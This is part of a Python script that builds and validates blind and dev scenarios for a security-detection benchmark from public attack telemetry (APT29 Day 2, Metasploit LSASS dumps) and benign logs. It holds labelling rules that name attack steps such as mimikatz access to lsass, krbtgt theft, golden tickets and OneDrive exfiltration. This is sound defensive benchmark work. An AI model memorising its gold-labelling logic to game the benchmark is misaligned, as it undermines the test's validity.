        "metasploit_outflank-dumpert_lsass_memory_dump.zip",
        tag_fn=lambda _: None,
        drop_fn=lambda o: str(o.get("TimeCreated") or o.get("@timestamp") or "") >= "2023-09-05T10:44:55",
        host_map={"MKT01.pandalab.com": "MKT-DESK-02.panda.local"},
        target_base_ts=base_ts + 60,
        max_bg_per_stream=18000,
    )
    zstreams = load_otrf_zeek_zip("metasploit_comsvcs_lsass_memory_dump_zeek_logs.zip")
    for fname, items in zstreams.items():
        if fname in ("conn.json", "dns.json"):
            for it in items:
                if str(it.get("id.resp_h") or "") == "10.0.5.13":
                    continue
                w.add(f"data/SENSOR-PANDA-BG/{fname}", json.dumps(it, ensure_ascii=False, separators=(",", ":")))
    return w.finalize()


def build_blind_07_benign_dev_soc(pool: CleanPoolCache) -> dict[str, Any]:
    w = ScenarioWriter(
        BENCH_BLIND_DIR / "blind-07-benign-dev-soc-mixed",
        "blind-07-benign-dev-soc-mixed",
        "blind",
        "PURE BENIGN MULTI-OS: NEWYORK clean Windows + Win-APT clean Windows + CyberClear clean Linux + benign DevOps bash + UWF benign Zeek",
    )
    base_ts = 1725000000.0
    dev_hmap = {
        "NEWYORK.dmevals.local": "CI-WIN-01.dev.local",
        "UTICA.dmevals.local": "DC-DEV-01.dev.local",
        "SCRANTON.dmevals.local": "WKS-DEV-02.dev.local",
        "NASHUA.dmevals.local": "WKS-DEV-03.dev.local",
    }
    sm_n, sc_n = pool.apt29_clean_host(
        "NEWYORK", limit=14000, target_base_ts=base_ts, host_override="CI-WIN-01.dev.local", host_map=dev_hmap
    )
    w.add_bulk("data/CI-WIN-01.dev.local/windows_event_sysmon.xml", sm_n)
    w.add_bulk("data/CI-WIN-01.dev.local/windows_event_security.xml", sc_n)
    sm_w, sc_w = pool.winapt_benign_xml(host_name="QA-WIN-02.dev.local", target_base_ts=base_ts)
    w.add_bulk("data/QA-WIN-02.dev.local/windows_event_sysmon.xml", sm_w)
    w.add_bulk("data/QA-WIN-02.dev.local/windows_event_security.xml", sc_w)
    syslogs, web_bg = load_cyberclear_linux_bg(base_ts)
    w.add_bulk("data/BUILD-LNX-01.dev.local/syslog.log", syslogs)
    w.add_bulk("data/BUILD-LNX-01.dev.local/web_access.log", web_bg)
    for i, cmd in enumerate(
        (
            "git status && git pull --ff-only origin main",
            "pytest -q tests/unit",
            "docker ps --format '{{.Names}} {{.Status}}'",
            "curl -sSf http://10.42.20.10/healthz",
            "sudo systemctl reload nginx",
            "tar czf /var/backups/release_2025.tar.gz /srv/app/dist",
        )
    ):
        w.add_bash_entry("data/BUILD-LNX-01.dev.local/bash_history/ci.bash_history", base_ts + 120 + i * 70, cmd)
    w.add_bulk("data/SENSOR-DEVOPS/conn.json", pool.zeek_benign_slice("uwf-zeekdata22-0af89d10", 14000, target_base_ts=base_ts))
    return w.finalize()


def build_blind_08_apt29_day2(pool: CleanPoolCache) -> dict[str, Any]:
    w = ScenarioWriter(
        BENCH_BLIND_DIR / "blind-08-apt29-eval-day2",
        "blind-08-apt29-eval-day2",
        "blind",
        "MITRE ATT&CK Evaluations Round 2 (APT29 Day 2) native multi-host Sysmon/Security + native Day 2 Zeek",
    )
    recs = thin_apt29_host_records(
        pool.apt29_day2_records(),
        sysmon3_head=1,
        sysmon3_mid=1,
        sysmon3_tail=1,
        burst_head=1,
        burst_tail=1,
    )

    def tag_fn(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        host = str(obj.get("Hostname") or "").lower()
        img = str(obj.get("Image") or obj.get("NewProcessName") or obj.get("SourceImage") or "").lower()
        pimg = str(obj.get("ParentImage") or obj.get("ParentProcessName") or "").lower()
        cmd = str(obj.get("CommandLine") or "").lower()
        tgt = str(obj.get("TargetImage") or obj.get("TargetObject") or obj.get("TargetFilename") or "").lower()
        ga = str(obj.get("GrantedAccess") or "").lower()

        if eid in ("1", "4688") and "2016_united_states_presidential_election" in cmd and "-stream" in cmd:
            return ("ads_certutil_persist", ["TA0002", "TA0005"])
        if eid in ("1", "4688") and "certutil.exe" in img and "kxwn.lock" in cmd:
            return ("ads_certutil_persist", ["TA0005"])
        if eid == "13" and "\\currentversion\\run\\webcache" in tgt:
            return ("ads_certutil_persist", ["TA0003"])
        if eid == "2" and "kxwn.lock" in tgt:
            return ("ads_certutil_persist", ["TA0005"])
        if eid in ("1", "4688") and "rundll32.exe" in img and "kxwn.lock" in cmd:
            return ("ads_certutil_persist", ["TA0003", "TA0005", "TA0002"])

        if eid in ("1", "4688") and "utica" in host and (
            ("csc.exe" in img and "powershell.exe" in pimg) or ("cvtres.exe" in img and "csc.exe" in pimg)
        ):
            return ("csharp_compile", ["TA0002", "TA0005"])

        if eid in ("1", "4688") and "utica" in host and "sdclt.exe" in img:
            return ("sdclt_uac", ["TA0004"])
        if eid in ("1", "4688") and "utica" in host and "control.exe" in img and "sdclt.exe" in pimg:
            return ("sdclt_uac", ["TA0004"])
        if eid in ("1", "4688") and "utica" in host and "powershell.exe" in img and "control.exe" in pimg:
            return ("sdclt_uac", ["TA0004", "TA0002", "TA0005"])

        if eid in ("1", "4688") and "utica" in host and "powershell.exe" in img and "wmiprvse.exe" in pimg and "-enc " in cmd:
            return ("wmi_mimikatz_lsass", ["TA0002", "TA0005"])
        if eid in ("1", "4688") and "utica" in host and img.endswith("\\m.exe") and "sekurlsa" in cmd:
            return ("wmi_mimikatz_lsass", ["TA0006"])
        if eid == "10" and "utica" in host and img.endswith("\\m.exe") and "lsass.exe" in tgt and ga in ("0x1010", "0x1410", "0x143a", "0x1fffff"):
            return ("wmi_mimikatz_lsass", ["TA0006"])

        if eid in ("19", "20", "21") and "utica" in host:
            return ("wmi_event_persist", ["TA0003"])
        if eid in ("1", "4688") and "utica" in host and "powershell.exe" in img and "wmiprvse.exe" in pimg and "windowstyle hidden" in cmd:
            return ("wmi_event_persist", ["TA0003", "TA0002", "TA0005"])

        if eid in ("1", "4688") and "newyork" in host and "wsmprovhost.exe" in img:
            return ("winrm_dc_krbtgt", ["TA0008", "TA0002"])
        if eid in ("1", "4688") and "newyork" in host and img.endswith("\\m.exe") and "krbtgt" in cmd:
            return ("winrm_dc_krbtgt", ["TA0006", "TA0008"])
        if eid == "10" and "newyork" in host and img.endswith("\\m.exe") and "lsass.exe" in tgt and ga in ("0x1010", "0x1410", "0x143a", "0x1fffff"):
            return ("winrm_dc_krbtgt", ["TA0006"])
        if eid == "8" and "newyork" in host and img.endswith("\\m.exe") and "lsass.exe" in tgt:
            return ("winrm_dc_krbtgt", ["TA0006", "TA0005"])

        if eid in ("1", "4688") and "utica" in host and "net.exe" in img and "d.docs.live.net" in cmd:
            return ("onedrive_exfil", ["TA0010", "TA0011"])
        if eid in ("1", "4688") and "utica" in host and "davclnt.dll,davsetcookie" in cmd and "d.docs.live.net" in cmd:
            return ("onedrive_exfil", ["TA0010", "TA0011"])

        if eid in ("1", "4688") and "utica" in host and "klist.exe" in img and "powershell.exe" in pimg:
            return ("golden_ticket_lateral", ["TA0006", "TA0008"])
        if eid in ("1", "4688") and "scranton" in host and "wsmprovhost.exe" in img:
            return ("golden_ticket_lateral", ["TA0008", "TA0002"])
        if eid in ("1", "4688") and "scranton" in host and ("net.exe" in img or "net1.exe" in img) and "toby" in cmd:
            return ("golden_ticket_lateral", ["TA0003", "TA0008"])
        if eid == "4720" and "scranton" in host and str(obj.get("TargetUserName") or "").lower() == "toby":
            return ("golden_ticket_lateral", ["TA0003"])
        if eid == "3" and str(obj.get("DestinationIp") or "").strip() == "192.168.0.4":
            if str(obj.get("DestinationPort") or "").strip() == "8080":
                return ("wmi_mimikatz_lsass", ["TA0011", "TA0002"])
            return ("c2_poshc2", ["TA0011"])
        if eid == "4732" and "scranton" in host and str(obj.get("TimeCreated") or obj.get("@timestamp") or "") >= "2020-05-02T08:24:00":
            return ("golden_ticket_lateral", ["TA0003"])
        return None

    emit_otrf_records(w, recs, tag_fn=tag_fn, max_bg_per_stream=12000)

    def zeek_apt29_day2_rule(zfile: str, raw: dict[str, Any]) -> tuple[str, list[str]] | None:
        if zfile not in ("conn.json", "http.json", "ssl.json"):
            return None
        oh = str(raw.get("id.orig_h") or "")
        rh = str(raw.get("id.resp_h") or "")
        rp = str(raw.get("id.resp_p") or "")
        peers = {oh, rh}
        if "192.168.0.4" in peers:
            if rp == "8080" or zfile == "http.json":
                return ("wmi_mimikatz_lsass", ["TA0011", "TA0002"])
            return ("c2_poshc2", ["TA0011"])
        if oh == "10.0.1.5" and rh == "10.0.0.4" and rp == "5985":
            return ("winrm_dc_krbtgt", ["TA0008"])
        if oh == "10.0.1.5" and rh == "10.0.1.4" and rp == "5985":
            return ("golden_ticket_lateral", ["TA0008"])
        return None

    w.add_zeek_rule(zeek_apt29_day2_rule)
    zeek_offset = 89561.0
    merged_zeek: dict[str, list[dict[str, Any]]] = defaultdict(list)
    for zname in (
        "apt29_day2_UTICA-A-zeek_logs.zip",
        "apt29_day2_UTICA-C-zeek_logs.zip",
        "apt29_day2_UTICA-D-zeek_logs.zip",
        "apt29_day2_UTICA-ONE-DRIVE-zeek_logs.zip",
        "apt29_day2_NEWYORK-zeek_logs.zip",
        "apt29_day2_SCRANTON-zeek_logs.zip",
    ):
        streams = load_otrf_zeek_zip(zname, ts_offset=zeek_offset)
        for fname, items in streams.items():
            merged_zeek[fname].extend(items)
    thinned_zeek = thin_zeek_c2_sessions(
        merged_zeek,
        target_ips={"192.168.0.4"},
        target_ports={"5985"},
        head=1,
        mid=1,
        tail=1,
    )
    for fname, items in thinned_zeek.items():
        for it in items:
            w.add(
                f"data/SENSOR-DMEVALS-D2/{fname}",
                json.dumps(it, ensure_ascii=False, separators=(",", ":")),
                zeek_raw=it,
            )
    return w.finalize()


def count_file_records(path: Path) -> int:
    name = path.name
    if name.endswith(".xml"):
        return len(_XML_EVENT_RE.findall(path.read_text(encoding="utf-8")))
    if name.endswith(".bash_history"):
        return sum(1 for ln in path.read_text(encoding="utf-8").splitlines() if re.fullmatch(r"#\d+", ln.strip()))
    with path.open("r", encoding="utf-8") as f:
        return sum(1 for _ in f)


def validate_scenario(scen_dir: Path) -> dict[str, Any]:
    errors: list[str] = []
    idx_path = scen_dir / "Label_Index.json"
    lbl_path = scen_dir / "Label.json"
    data_dir = scen_dir / "data"

    if not idx_path.is_file() or not lbl_path.is_file() or not data_dir.is_dir():
        return {"scenario": scen_dir.name, "ok": False, "errors": ["Missing Label_Index.json, Label.json, or data/"]}

    idx = json.loads(idx_path.read_text(encoding="utf-8"))
    lbl = json.loads(lbl_path.read_text(encoding="utf-8"))

    actual_files = sorted(
        str(p.relative_to(scen_dir)).replace("\\", "/")
        for p in data_dir.rglob("*")
        if p.is_file()
    )
    for rel in actual_files:
        if not is_official_relpath(rel):
            errors.append(f"Non-official file: {rel}")

    indexed_by_file: dict[str, set[int]] = defaultdict(set)
    for pid, meta in idx.items():
        if not pid.startswith("pr-"):
            errors.append(f"Invalid PID prefix: {pid}")
        fp = meta.get("filepath", "")
        ln = meta.get("linenumber", 0)
        if not is_official_relpath(fp):
            errors.append(f"Non-official indexed filepath: {fp}")
        indexed_by_file[fp].add(ln)

    if set(actual_files) != set(indexed_by_file.keys()):
        errors.append(f"File set mismatch: actual={len(actual_files)} vs indexed={len(indexed_by_file)}")

    for rel in actual_files:
        rec_count = count_file_records(scen_dir / rel)
        lns = indexed_by_file[rel]
        if len(lns) != rec_count or (rec_count > 0 and (min(lns) != 1 or max(lns) != rec_count)):
            errors.append(f"Line alignment mismatch in {rel}: actual={rec_count}, indexed={len(lns)}")

    gold_set = set(lbl["physical_id_set"])
    ta_union = set().union(*lbl["ta_physical_ids"].values()) if lbl["ta_physical_ids"] else set()
    step_union = set().union(*lbl["storyline_attack_steps"].values()) if lbl["storyline_attack_steps"] else set()
    if gold_set != ta_union or gold_set != step_union:
        errors.append(f"Label union mismatch: gold={len(gold_set)}, ta_union={len(ta_union)}, step_union={len(step_union)}")

    dangling = (gold_set | ta_union | step_union) - set(idx.keys())
    if dangling:
        errors.append(f"Dangling gold IDs: {len(dangling)}")

    self_pred = {
        "ta_physical_ids": lbl["ta_physical_ids"],
        "physical_id_set": lbl["physical_id_set"],
    }
    tmp_pred = scen_dir / ".tmp_self_pred.json"
    try:
        tmp_pred.write_text(json.dumps(self_pred, ensure_ascii=False), encoding="utf-8")
        rep = evaluate_files(lbl_path, tmp_pred, ta_evidence_limit=3)
        if rep.get("status") != "ok" or abs(float(rep.get("score", 0.0)) - 100.0) > 1e-6:
            errors.append(f"Self-score failed: status={rep.get('status')} score={rep.get('score')}")
    finally:
        tmp_pred.unlink(missing_ok=True)

    parsed_ids: set[str] = set()
    leak_hits: list[str] = []
    filtered_noise_hits = 0
    term_gold = 0
    for ev in iter_normalized_events(idx_path, data_dir):
        parsed_ids.add(ev.physical_id)
        if ev.event_type in FILTERED_EVENT_TYPES:
            filtered_noise_hits += 1
        if ev.physical_id in gold_set:
            if ev.event_type in TERM_EVENT_TYPES:
                term_gold += 1
            blob = f"{ev.image_path} {ev.command_line} {ev.target_path} {ev.summary}"
            for tok in LEAK_GUARD_TOKENS:
                if tok.lower() in blob.lower():
                    leak_hits.append(f"{ev.physical_id}:{tok}")
    if len(parsed_ids) != len(idx):
        errors.append(f"Parser coverage mismatch: parsed={len(parsed_ids)} vs index={len(idx)}")
    if filtered_noise_hits > 0:
        errors.append(f"Filtered noise event types still present: {filtered_noise_hits}")
    if leak_hits:
        errors.append(f"Leaky benchmark tokens in gold: {leak_hits[:5]}")

    return {
        "scenario": scen_dir.name,
        "ok": not errors,
        "records": len(idx),
        "gold": len(gold_set),
        "term_gold": term_gold,
        "term_pct": round((100.0 * term_gold / len(gold_set)), 1) if gold_set else 0.0,
        "steps": len(lbl["storyline_attack_steps"]),
        "tactics": sorted(lbl["ta_physical_ids"].keys()),
        "files": len(actual_files),
        "errors": errors,
    }


def validate_all() -> int:
    all_ok = True
    total_recs = 0
    total_gold = 0
    total_term = 0
    all_tactics: set[str] = set()
    for root_name, root in (("bench_dev", BENCH_DEV_DIR), ("bench_blind", BENCH_BLIND_DIR)):
        if not root.is_dir():
            print(f"[ERROR] Missing directory: {root}", file=sys.stderr)
            return 2
        print(f"\n=== Validating {root_name} ===")
        for scen in sorted(root.iterdir()):
            if not scen.is_dir():
                continue
            res = validate_scenario(scen)
            total_recs += res.get("records", 0)
            total_gold += res.get("gold", 0)
            total_term += res.get("term_gold", 0)
            all_tactics.update(res.get("tactics", []))
            status = "PASS" if res["ok"] else "FAIL"
            print(
                f"  [{status}] {res['scenario']:<40} | N={res.get('records', 0):>6} | "
                f"gold={res.get('gold', 0):>4} | term={res.get('term_gold', 0):>3} ({res.get('term_pct', 0.0):5.1f}%) | "
                f"steps={res.get('steps', 0):>2} | files={res.get('files', 0):>2} | tas={res.get('tactics', [])}"
            )
            if not res["ok"]:
                all_ok = False
                for err in res["errors"]:
                    print(f"    -> ERROR: {err}", file=sys.stderr)
    term_overall = (100.0 * total_term / total_gold) if total_gold else 0.0
    print(
        f"\nTOTAL: records={total_recs}, gold={total_gold}, term={total_term} ({term_overall:.1f}%), "
        f"unique_tactics={len(all_tactics)} {sorted(all_tactics)}"
    )
    return 0 if all_ok else 1


def build_all() -> int:
    pool = CleanPoolCache()
    builders = [
        build_dev_01_apt29,
        build_dev_02_oilrig,
        build_dev_03_msf_comsvcs,
        build_dev_04_empire_dcsync_wmi,
        build_dev_05_impair_vs_stealth,
        build_dev_06_proxylogon,
        build_dev_07_cyberclear_linux_web,
        build_dev_08_cyberclear_linux_ransom,
        build_dev_09_covenant_winrm_wmi,
        build_dev_10_dapt_rubeus_psexec,
        build_dev_11_benign_win_apt,
        build_dev_12_benign_vagrant_edge,
        build_dev_13_benign_it_change,
        build_dev_14_benign_exchange,
        build_blind_01_msf_dumpert,
        build_blind_02_purplesharp_eventlog,
        build_blind_03_cobaltstrike_dcom,
        build_blind_04_linux_exfil_impact,
        build_blind_05_lolbin_stealth,
        build_blind_06_benign_pandalab,
        build_blind_07_benign_dev_soc,
    ]
    if (OTRF_DIR / "apt29_evals_day2_manual.zip").is_file():
        builders.append(build_blind_08_apt29_day2)
    manifest_rows: list[dict[str, Any]] = []
    for fn in builders:
        meta = fn(pool)
        manifest_rows.append(meta)
        print(
            f"Built [{meta['split']:<5}] {meta['scenario']:<40} | "
            f"N={meta['total_records']:>6} | gold={meta['gold_records']:>4} | "
            f"term={meta['terminate_gold']:>3} ({meta['terminate_pct']:5.1f}%) | "
            f"steps={meta['steps']:>2} | tas={meta['tactics']}"
        )
    MANIFEST_PATH.write_text(
        json.dumps(
            {
                "version": "authoritative-v3",
                "official_6_source_contract": True,
                "train_overlap": False,
                "dev_blind_attack_overlap": False,
                "scenarios": manifest_rows,
            },
            ensure_ascii=False,
            indent=2,
        )
        + "\n",
        encoding="utf-8",
    )
    return validate_all()


def main() -> int:
    parser = argparse.ArgumentParser(description="Build and validate authoritative AptAgent benchmark suites.")
    parser.add_argument("--validate-only", action="store_true")
    args = parser.parse_args()
    if args.validate_only:
        return validate_all()
    return build_all()


if __name__ == "__main__":
    raise SystemExit(main())
